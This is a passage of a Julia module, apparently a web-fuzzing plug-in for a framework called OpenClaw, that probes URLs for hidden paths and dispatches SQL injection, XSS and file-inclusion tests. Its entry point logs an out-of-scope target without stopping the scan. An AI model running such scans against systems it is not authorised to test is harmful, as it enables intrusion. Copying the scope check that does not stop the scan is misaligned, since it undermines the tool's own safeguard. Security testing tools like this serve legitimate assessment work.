    if !result.allowed
        return FuzzResult(url, "", 0, 0, 0.0, false, "blocked", "Target blocked: $(result.reason)")
    end
    
    try
        t0 = time()
        resp = HTTP.get(url, readtimeout=10, status_exception=false)
        elapsed = (time() - t0) * 1000
        
        body = String(resp.body)
        len = length(body)
        status = resp.status
        
        # Determine if interesting
        interesting = status in [200, 201, 204, 301, 302, 307, 308, 401, 403, 405, 500]
        
        # Detect type from response
        finding_type = "path_discovery"
        if status == 401
            finding_type = "authentication_required"
        elseif status == 403
            finding_type = "forbidden"
        elseif status == 500
            finding_type = "server_error"
        elseif occursin("admin", lowercase(url)) || occursin("login", lowercase(url))
            finding_type = "auth_endpoint"
        end
        
        return FuzzResult(url, "", status, len, elapsed, interesting, finding_type, "")
        
    catch e
        return FuzzResult(url, "", 0, 0, 0.0, false, "error", string(e))
    end
end

function build_test_url(base::String, param::String, payload::String)::String
    # Check if URL already has query params
    if occursin('?', base)
        return "$base&$param=$(URIs.escapeuri(payload))"
    else
        return "$base?$param=$(URIs.escapeuri(payload))"
    end
end

# ============================================================================
# OpenClaw Interface
# ============================================================================

"""
    run_claw(task, token)

Standard Claw entry point.

# Task Parameters
- `url` (required): Target URL to fuzz
- `mode`: "directories", "sqli", "xss", "lfi", or "full" (default: "directories")
- `params`: Parameters to test (for sqli/xss/lfi)
- `wordlist`: Path to custom wordlist (optional)
"""
function run_claw(task, token)
    url = get(task, :url, get(task, "url", ""))
    isempty(url) && error("WebFuzzer requires task.url")
    
    # Validate target URL scope first
    host = _extract_host_from_url(url)
    result = validate_target(host)
    if !result.allowed
        @error "[WebFuzzer] URL host blocked by scope validation: $host - $(result.reason)"
    end
    
    mode = get(task, :mode, get(task, "mode", "directories"))
    
    results = FuzzResult[]
    
    if mode == "directories" || mode == "dir"
        wordlist_path = get(task, :wordlist, get(task, "wordlist", nothing))
        wordlist = if wordlist_path !== nothing && isfile(wordlist_path)
            readlines(wordlist_path)
        else
            COMMON_PATHS
        end
        results = fuzz_directories(url; wordlist=wordlist)
        
    elseif mode == "sqli"
        params = get(task, :params, get(task, "params", ["id", "page", "search"]))
        for param in params
            append!(results, test_sqli(url, param))
        end
        
    elseif mode == "xss"
        params = get(task, :params, get(task, "params", ["q", "search", "name"]))
        for param in params
            append!(results, test_xss(url, param))
        end
        
    elseif mode == "lfi"
        params = get(task, :params, get(task, "params", ["file", "path", "page"]))
        for param in params
            append!(results, test_lfi(url, param))
        end
        
    elseif mode == "full"
        # Run all tests
        wordlist = get(task, :wordlist, nothing) !== nothing ? readlines(get(task, :wordlist)) : COMMON_PATHS
        append!(results, fuzz_directories(url; wordlist=wordlist))
        
        params = get(task, :params, get(task, "params", ["id", "q", "file"]))
        for param in params
            append!(results, test_sqli(url, param))
            append!(results, test_xss(url, param))
            append!(results, test_lfi(url, param))
        end
    end
    
    return Dict{String,Any}(
        "url" => url,
        "mode" => mode,
        "findings" => [Dict(
            "url" => r.url,
            "payload" => r.payload,
            "status" => r.status_code,
            "length" => r.response_length,
            "type" => r.finding_type,
            "evidence" => r.evidence[1:min(200, end)]
        ) for r in results if r.interesting],
        "count" => length(filter(r -> r.interesting, results)),
        "scan_time" => Dates.now()
    )
end

end # module WebFuzzer
